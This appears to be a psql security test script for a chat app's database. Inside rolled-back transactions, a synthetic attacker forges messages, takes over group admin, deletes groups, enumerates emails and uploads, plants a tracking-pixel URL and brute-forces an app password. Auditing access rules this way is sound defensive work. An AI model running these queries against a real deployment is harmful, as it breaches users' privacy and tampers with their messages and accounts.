-- Each case runs as the `authenticated` role with forged-free, legitimately
-- issued claims for a synthetic user, inside a transaction that is rolled back.
-- A row tagged RESULT shows what the attacker achieved.
\set QUIET on
\set ON_ERROR_STOP off
\pset tuples_only on
\pset format unaligned

\echo '--- C01 group member rewrites another member''s message text and sender'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
update public.messages set content = 'Meeting cancelled', sender_email = 'alice@example.test'
  where id = '33333333-3333-3333-3333-333333333333';
select 'RESULT C01 rows_now=' || content || ' / sender=' || sender_email from public.messages where id = '33333333-3333-3333-3333-333333333333';
rollback;

\echo '--- C02 group member removes the admin and makes self admin'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
update public.conversations set participant_emails = array['mallory@example.test','bob@example.test'],
  group_admin_email = 'mallory@example.test' where id = '11111111-1111-1111-1111-111111111111';
reset role;
select 'RESULT C02 members=' || array_to_string(participant_emails, ',') || ' admin=' || group_admin_email
  from public.conversations where id = '11111111-1111-1111-1111-111111111111';
rollback;

\echo '--- C03 group member adds an outsider without admin approval'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
update public.conversations set participant_emails = array_append(participant_emails, 'carol@example.test')
  where id = '11111111-1111-1111-1111-111111111111';
reset role;
select 'RESULT C03 members=' || array_to_string(participant_emails, ',') from public.conversations where id = '11111111-1111-1111-1111-111111111111';
rollback;

\echo '--- C04 group member deletes the whole group (cascades every message)'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
delete from public.conversations where id = '11111111-1111-1111-1111-111111111111';
reset role;
select 'RESULT C04 group_rows_left=' || count(*) from public.conversations where id = '11111111-1111-1111-1111-111111111111';
select 'RESULT C04 group_messages_left=' || count(*) from public.messages where conversation_id = '11111111-1111-1111-1111-111111111111';
rollback;

\echo '--- C05 any signed-in user enumerates every account email'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
select 'RESULT C05 visible_emails=' || string_agg(email, ',' order by email) from public.profiles;
rollback;

\echo '--- C06 any signed-in user reads stories of strangers plus who viewed them'
begin;
reset role;
insert into public.stories (user_email, file_url, media_type, viewed_by, created_by)
  values ('carol@example.test', 'https://x/c.jpg', 'image', array['bob@example.test'], '00000000-0000-0000-0000-00000000000c');
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
select 'RESULT C06 story_of=' || user_email || ' viewed_by=' || array_to_string(viewed_by, ',') from public.stories;
rollback;

\echo '--- C07 user drags strangers into a new group without consent'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
insert into public.conversations (participant_emails, participant_names, is_group, group_name, group_admin_email)
  values (array['mallory@example.test','carol@example.test','bob@example.test'], array['M','C','B'], true, 'Free crypto', 'mallory@example.test');
reset role;
select 'RESULT C07 spam_groups=' || count(*) from public.conversations where group_name = 'Free crypto';
rollback;

\echo '--- C08 user forges call-history rows involving other people'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
insert into public.calls (caller_email, callee_email, call_type, duration_seconds)
  values ('alice@example.test', 'mallory@example.test', 'video', 3600);
reset role;
select 'RESULT C08 forged_calls=' || count(*) from public.calls where caller_email = 'alice@example.test';
rollback;

\echo '--- C09 anonymous (not signed in) caller lists every uploaded object'
begin;
reset role;
insert into storage.objects (bucket_id, name, owner_id) values
  ('uploads', '00000000-0000-0000-0000-00000000000a/1700000000-passport_scan.jpg', '00000000-0000-0000-0000-00000000000a');
set local role anon;
select 'RESULT C09 anon_sees=' || name from storage.objects;
rollback;

\echo '--- C10 signed-in stranger (no shared chat) lists another user''s uploads'
begin;
reset role;
insert into storage.objects (bucket_id, name, owner_id) values
  ('uploads', '00000000-0000-0000-0000-00000000000a/1700000000-passport_scan.jpg', '00000000-0000-0000-0000-00000000000a');
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-00000000000c","email":"carol@example.test"}';
select 'RESULT C10 stranger_sees=' || count(*) from storage.objects;
rollback;

\echo '--- C11 message pointing at an external tracking URL'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
insert into public.messages (conversation_id, sender_email, content, message_type, file_url)
  values ('11111111-1111-1111-1111-111111111111', 'mallory@example.test', '', 'image', 'https://tracker.example/pixel.png');
reset role;
select 'RESULT C11 tracking_msgs=' || count(*) from public.messages where file_url like 'https://tracker%';
rollback;

\echo '--- C12 brute-force the app password (5 wrong guesses, then the right one)'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-00000000000a","email":"alice@example.test"}';
select public.set_app_password('correct-horse');
select public.verify_app_password('guess' || g) from generate_series(1,5) g;
select 'RESULT C12 sixth_try_with_correct_pw=' || public.verify_app_password('correct-horse');
rollback;

\echo '--- N01 (control) non-member reads a 1:1 conversation message'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
select 'RESULT N01 leaked_rows=' || count(*) from public.messages where conversation_id = '22222222-2222-2222-2222-222222222222';
rollback;

\echo '--- N02 (control) insert a message with someone else as sender'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
insert into public.messages (conversation_id, sender_email, content)
  values ('11111111-1111-1111-1111-111111111111', 'alice@example.test', 'forged');
rollback;

\echo '--- N03 (control) read password hashes'
begin;
set local role authenticated;
set local request.jwt.claims = '{"sub":"00000000-0000-0000-0000-0000000000ee","email":"mallory@example.test"}';
select 'RESULT N03 hashes=' || count(*) from public.profile_secrets;
rollback;

\echo '--- N04 (control) anonymous reads profiles'
begin;
set local role anon;
select 'RESULT N04 anon_profiles=' || count(*) from public.profiles;
rollback;

\echo '--- I01 server operator (DB dump) reads message plaintext'
select 'RESULT I01 plaintext_in_db=' || content from public.messages order by content;
